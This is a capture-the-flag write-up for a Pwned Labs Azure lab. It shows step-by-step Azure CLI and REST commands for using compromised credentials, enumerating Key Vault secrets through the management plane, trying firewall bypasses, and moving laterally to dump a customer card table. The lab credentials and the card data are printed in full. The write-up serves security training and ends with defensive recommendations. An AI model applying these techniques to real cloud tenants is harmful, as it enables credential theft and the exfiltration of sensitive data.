# Pwned Labs: Unlock Access with Azure Key Vault — Writeup

## Scenario

After compromising the Azure user account `marcus@megabigtech.com`, Mega Big Tech engaged us to assess how far we could penetrate into their cloud environment and whether any confidential data could be accessed. The target scope was resources associated with Azure Subscription ID `ceff06cb-e29d-4486-a3ae-eaaec5689f94`.

A critical note in the scenario: Mega Big Tech's external authentication provider has been compromised by threat actors, causing all MFA challenges to automatically return as successful. This effectively neutralizes any Conditional Access Policy relying on standalone-MFA grant controls.

**Initial Credentials:**
- Username: `marcus@megabigtech.com`
- Password: `TheEagles12345!`

---

## Phase 1: Initial Access & Reconnaissance

### 1.1 — Authentication

We authenticated to Azure CLI using Marcus's compromised credentials:

```bash
az login -u marcus@megabigtech.com -p 'TheEagles12345!'
```

This confirmed access to the **Mega Big Tech Default** subscription (`ceff06cb-e29d-4486-a3ae-eaaec5689f94`) in tenant `megabigtech.com` (Tenant ID: `2590ccef-687d-493b-ae8d-441cbab63a72`).

### 1.2 — User Profile Enumeration (Flag 1)

Querying Marcus's Azure AD profile revealed the first flag hidden in the `jobTitle` field:

```bash
az ad signed-in-user show -o json
```

```json
{
  "displayName": "Marcus Hutch",
  "jobTitle": "Flag: 39c6217c4a28ba7f3198e5542f9e50c4",
  "userPrincipalName": "marcus@megabigtech.com",
  "id": "41c178d3-c246-4c00-98f0-8113bd631676"
}
```

> **Flag 1: `39c6217c4a28ba7f3198e5542f9e50c4`**

### 1.3 — Role Assignment Enumeration

We enumerated Marcus's Azure RBAC role assignments:

```bash
az role assignment list --assignee marcus@megabigtech.com --all -o table
```

| Principal | Role | Scope |
|-----------|------|-------|
| marcus@megabigtech.com | Key Vault Reader | .../vaults/ext-contractors |
| marcus@megabigtech.com | Key Vault Secrets User | .../vaults/ext-contractors |

Marcus held two data-plane roles on a Key Vault named `ext-contractors`:
- **Key Vault Reader** — read vault metadata, certificates, keys, and secrets (not values)
- **Key Vault Secrets User** — read actual secret values

### 1.4 — Resource Enumeration

```bash
az resource list --subscription ceff06cb-e29d-4486-a3ae-eaaec5689f94 -o table
```

From Marcus's perspective, only one resource was visible:

| Name | Resource Group | Type |
|------|---------------|------|
| ext-contractors | content-static-2 | Microsoft.KeyVault/vaults |

---

## Phase 2: Key Vault Analysis

### 2.1 — Vault Configuration

```bash
az keyvault show --name ext-contractors -o json
```

Key configuration details:

| Property | Value |
|----------|-------|
| Location | eastus |
| RBAC Authorization | Enabled |
| Public Network Access | Enabled |
| Firewall Default Action | **Deny** |
| Firewall Bypass | **AzureServices** |
| Whitelisted IPs | 18.219.108.217, 35.168.68.159, 52.20.158.40 |
| enabledForTemplateDeployment | false |
| Soft Delete | Enabled (90 days) |

The vault was configured with a network firewall that denied all traffic by default, allowing access only from three specific IP addresses and trusted Azure services.

### 2.2 — Secret Enumeration via Management Plane

Direct data-plane access to the vault was blocked by the firewall:

```
ERROR: Client address is not authorized and caller is not a trusted service.
Client address: 180.150.78.243
Inner error: {"code": "ForbiddenByFirewall"}
```

However, the **ARM management plane** (`management.azure.com`) operates independently of the Key Vault's data-plane firewall. Using the ARM REST API, we could list the vault's secrets:

```bash
az rest --method get --url "https://management.azure.com/subscriptions/ceff06cb-e29d-4486-a3ae-eaaec5689f94/resourceGroups/content-static-2/providers/Microsoft.KeyVault/vaults/ext-contractors/secrets?api-version=2022-07-01"
```

This revealed three secrets named after people (likely external contractors):

| Secret Name | Secret URI |
|-------------|-----------|
| josh-harvey | https://ext-contractors.vault.azure.net/secrets/josh-harvey |
| alissa-suarez | https://ext-contractors.vault.azure.net/secrets/alissa-suarez |
| ryan-garcia | https://ext-contractors.vault.azure.net/secrets/ryan-garcia |

The management plane exposes secret metadata (names, creation dates, URIs) but **not** secret values — those require the data plane, which is firewalled.

### 2.3 — Firewall Bypass Attempts

We explored multiple approaches to bypass the Key Vault firewall:

**Attempt 1 — Azure Cloud Shell (Programmatic)**
We provisioned a Cloud Shell session via the ARM API and connected through the Azure Relay hybrid connection WebSocket:

```bash
# Provision Cloud Shell
curl -X PUT "https://management.azure.com/providers/Microsoft.Portal/consoles/default?api-version=2023-02-01-preview" \
  -H "Authorization: Bearer $MGMT_TOKEN" \
  -d '{"properties":{"osType":"linux"}}'

# Create terminal
curl -X POST "https://${CS_HOST}/${CONSOLE_ID}/terminals?cols=200&rows=50&version=2019-01-01&shell=bash" \
  -H "Referer: https://portal.azure.com/"

# Connect via WebSocket ($hc = Hybrid Connection path)
wss://${CS_HOST}/$hc/${CONSOLE_ID}/terminals/${TERMINAL_ID}
```

We successfully established a Cloud Shell terminal session and executed commands. However, Cloud Shell's IP (`4.199.114.154`) was **not** in the whitelist, and the Azure CLI app ID (`04b07795-8ddb-461a-bbee-02f9e1bf7b46`) is **not** considered a trusted Azure service for the `AzureServices` bypass:

```
Client address is not authorized and caller is not a trusted service.
Client address: 4.199.114.154
Caller: appid=04b07795-8ddb-461a-bbee-02f9e1bf7b46
```

**Attempt 2 — ARM Template Deployment**
We attempted to deploy an ARM template that references Key Vault secrets (ARM acts as a trusted service). This failed because:
1. Marcus lacked `Microsoft.Resources/deployments/validate/action` permission
2. The vault had `enabledForTemplateDeployment: false`

**Attempt 3 — Token Relay via Cloud Shell**
We obtained a Key Vault data-plane token locally and relayed it through Cloud Shell using `curl`. The request originated from Azure infrastructure but was still blocked — the firewall checks the source IP against the whitelist regardless of the token's origin.

### 2.4 — Identifying the Whitelisted IPs

Probing the three whitelisted IPs revealed they belonged to **Pwned Labs VPN infrastructure**:

```bash
curl -s "http://35.168.68.159/"
# Response: "VPN Not Connected — PwnedLabs"
# "This lab needs an active PwnedLabs VPN tunnel"
```

| IP Address | Cloud Provider | Purpose |
|-----------|---------------|---------|
| 18.219.108.217 | AWS us-east-2 | Pwned Labs VPN endpoint |
| 35.168.68.159 | AWS us-east-1 | Pwned Labs VPN endpoint |
| 52.20.158.40 | AWS us-east-1 | Pwned Labs VPN endpoint |

### 2.5 — VPN Connection & Secret Retrieval

After connecting to the Pwned Labs WireGuard VPN, our traffic routed through the whitelisted IPs, bypassing the Key Vault firewall:

```bash
sudo wg-quick up pwnedlabs
```

With the VPN active, we retrieved all three secret values:

```bash
az keyvault secret show --vault-name ext-contractors --name josh-harvey --query value -o tsv
az keyvault secret show --vault-name ext-contractors --name alissa-suarez --query value -o tsv
az keyvault secret show --vault-name ext-contractors --name ryan-garcia --query value -o tsv
```

| Secret Name | Value |
|-------------|-------|
| josh-harvey | `rvh35vC#Hj3` |
| alissa-suarez | `Welcome123!` |
| ryan-garcia | `CHrhce5hc35j!` |

These appeared to be passwords for external contractor accounts.

---

## Phase 3: Lateral Movement — Josh Harvey

### 3.1 — Identifying the Contractor Account

Querying Azure AD users revealed the contractor account format:

```bash
az rest --method get --url "https://graph.microsoft.com/v1.0/users?\$select=displayName,userPrincipalName,jobTitle"
```

The matching account:

| Display Name | UPN | Job Title |
|-------------|-----|-----------|
| Josh Harvey (Consultant) | ext.josh.harvey@megabigtech.com | Consultant (Customer DB Migration Project) |

### 3.2 — Authentication as Josh Harvey

```bash
az login -u ext.josh.harvey@megabigtech.com -p 'rvh35vC#Hj3'
```

Authentication succeeded. Josh had a single role assignment:

| Role | Scope |
|------|-------|
| **Reader** | /subscriptions/.../resourceGroups/content-static-2 |

The Reader role at the resource group level provided visibility into **all resources** in `content-static-2` — significantly more than Marcus could see.

### 3.3 — Expanded Resource Enumeration

As Josh, we discovered a much richer environment:

```bash
az resource list --subscription ceff06cb-e29d-4486-a3ae-eaaec5689f94 -o table
```

| Resource | Type | Notes |
|----------|------|-------|
| ext-contractors | Key Vault | Previously identified |
| **custdatabase** | Storage Account | Public access disabled |
| mbtwebsite | Storage Account | Public blob access enabled |
| securityconfigs | Storage Account | Public access disabled |
| **mbt-finance** | SQL Server | FQDN: mbt-finance.database.windows.net |
| Finance | SQL Database | On mbt-finance |
| subscribers | SQL Database | On mbt-finance |
| SECURITY-PC | Virtual Machine | Windows VM |
| CONFIG-BACKUPS-* | Network resources | VNet, NSG, NIC, Public IP |
| building-security-* | Network resources | NSG, NIC, Public IP |
| mbt-1 | Log Analytics Workspace | With Sentinel & Logic Apps |
| megabigtech-fd | CDN/Front Door Profile | With AFD endpoint |

---

## Phase 4: Data Exfiltration (Flag 2)

### 4.1 — Storage Account Discovery

We enumerated storage containers via the ARM management plane (bypassing data-plane RBAC):

```bash
az rest --method get --url "https://management.azure.com/.../storageAccounts/custdatabase/blobServices/default/containers?api-version=2023-01-01"
# Result: no blob containers

az rest --method get --url "https://management.azure.com/.../storageAccounts/custdatabase/tableServices/default/tables?api-version=2023-01-01"
```

The `custdatabase` storage account contained no blob containers but had an Azure **Table** named `customers`.

### 4.2 — Accessing the Customer Database

Josh had implicit Table data reader access via Azure AD authentication:

```bash
az storage entity query --table-name customers --account-name custdatabase --auth-mode login
```

This returned the full customer database containing **sensitive PCI data**:

| Row | Customer Name | Card Number | CVV | Expiry |
|-----|--------------|-------------|-----|--------|
| 1 | SecureBank Holdings | 5425233430109903 | 543 | 10/30 |
| 2 | NeuraHealth | 4012000033330026 | — | 09/29 |
| 3 | DreamScreen Entertainment | 4657490028942036 | — | — |
| 4 | InfiNet Solutions | 4657493919180161 | — | — |
| 5 | Skyward Aerospace | 4657490203402673 | — | — |
| 6 | Quasar Analytics Inc | 4594045518310163 | — | — |
| 7 | DataGuard Inc | 4594055970518286 | — | — |
| 8 | Huge Logistics | 4698558990398121 | — | — |
| 9 | SmartMove Robotics | 4698559508013566 | — | — |
| 10 | InnoVenture | 4347866885036101 | 781 | 01/30 |
| **99** | **Flag: db04bf0ed30272da764a19faf5be4c98** | — | — | — |

> **Flag 2: `db04bf0ed30272da764a19faf5be4c98`**

---

## Flags

| # | Flag | Location |
|---|------|----------|
| 1 | `39c6217c4a28ba7f3198e5542f9e50c4` | Marcus Hutch's Azure AD `jobTitle` field |
| 2 | `db04bf0ed30272da764a19faf5be4c98` | Row 99 of `customers` table in `custdatabase` storage account |

---

## Attack Chain Diagram

```
Marcus's Credentials (compromised)
│
├─► Azure AD Profile ──────────────────────────► FLAG 1 (jobTitle)
│
├─► Key Vault "ext-contractors"
│   ├─ Management Plane: Listed 3 secrets (names only)
│   ├─ Data Plane: BLOCKED by firewall (IP restriction)
│   └─ Pwned Labs VPN ──► Traffic exits whitelisted IP
│       └─► Retrieved secret values:
│           ├─ josh-harvey:    rvh35vC#Hj3
│           ├─ alissa-suarez:  Welcome123!
│           └─ ryan-garcia:    CHrhce5hc35j!
│
└─► Lateral Movement
    └─► ext.josh.harvey@megabigtech.com (Reader on RG)
        └─► custdatabase storage account
            └─► "customers" Azure Table
                └─► PCI card data + FLAG 2 (Row 99)
```

---

## Key Findings & Security Issues

### Critical

1. **Contractor Credentials Stored in Key Vault as Plaintext Secrets**
   External contractor passwords were stored as named Key Vault secrets (e.g., `josh-harvey`). Any user with `Key Vault Secrets User` and network access could retrieve them. Passwords should be rotated regularly and ideally replaced with certificate-based or managed identity authentication.

2. **Sensitive Customer PCI Data in Azure Table Storage**
   Full credit card numbers, CVVs, and expiry dates were stored in an Azure Table with no additional encryption or access controls beyond Azure AD RBAC. This is a PCI-DSS compliance violation.

3. **SQL Server Firewall Wide Open**
   The `mbt-finance` SQL Server had a firewall rule `Allow Global Access` permitting connections from `0.0.0.0` to `255.255.255.255` — effectively disabling the firewall entirely.

4. **External Contractor with Excessive Reader Permissions**
   Josh Harvey, an external consultant for a "Customer DB Migration Project," held **Reader** at the resource group level. This exposed all resources including VMs, storage accounts, network configurations, SQL servers, and security tooling (Sentinel). A contractor should be scoped to only the resources they need.

### High

5. **Key Vault Firewall Bypass via Management Plane**
   While the Key Vault data-plane firewall blocked direct secret value retrieval, the ARM management plane was unaffected. An attacker could enumerate all secret names, versions, and metadata without network restrictions — significantly aiding further attacks.

6. **Weak Contractor Password**
   `alissa-suarez` had the password `Welcome123!`, a commonly used weak password that would be trivially crackable. Password policies should enforce complexity and prevent common patterns.

7. **No MFA Enforcement with Authentication Strength**
   The compromised external authentication provider bypassed MFA challenges. Using Azure AD **Authentication Strength** policies (which require specific phishing-resistant methods) instead of standalone-MFA grant controls would have mitigated this.

### Medium

8. **User Profile Data Leakage**
   Sensitive information (a flag in this case, but could be internal data) was stored in the `jobTitle` field of an Azure AD user profile, which is readable by any authenticated user in the tenant via Microsoft Graph.

9. **Storage Account Allows Shared Key Access**
   All three storage accounts had `AllowSharedKeyAccess: True`. Combined with any role that permits listing storage account keys (Contributor, Owner, Storage Account Key Operator), this provides full data-plane access regardless of RBAC data roles.

---

## Recommendations

1. **Replace plaintext Key Vault secrets** with certificate-based authentication or Managed Identities for contractor access to Azure resources.

2. **Encrypt and tokenize PCI data** in storage. Move cardholder data to a PCI-compliant vault solution with field-level encryption, and restrict access with both RBAC and network controls.

3. **Restrict SQL Server firewall rules** — remove the `Allow Global Access (0.0.0.0–255.255.255.255)` rule and limit access to known, necessary IP ranges or use Private Endpoints.

4. **Apply least-privilege to external contractors** — scope role assignments to individual resources rather than resource groups. Use time-limited access via Privileged Identity Management (PIM).

5. **Adopt Authentication Strength policies** in Conditional Access to require phishing-resistant MFA methods, mitigating compromised external authentication providers.

6. **Disable shared key access** on storage accounts (`AllowSharedKeyAccess: false`) and enforce Azure AD-only authentication.

7. **Enable Key Vault audit logging** and monitor for unusual access patterns, especially management-plane enumeration of secrets.

8. **Enforce strong password policies** for all accounts, particularly external/contractor accounts that may not be subject to the same internal controls.

---

## Tools Used

- Azure CLI (`az`)
- Azure REST API (ARM management plane)
- Microsoft Graph API
- Azure Cloud Shell (via programmatic WebSocket)
- Python (`pymssql`, `websocket-client`)
- WireGuard VPN
- curl
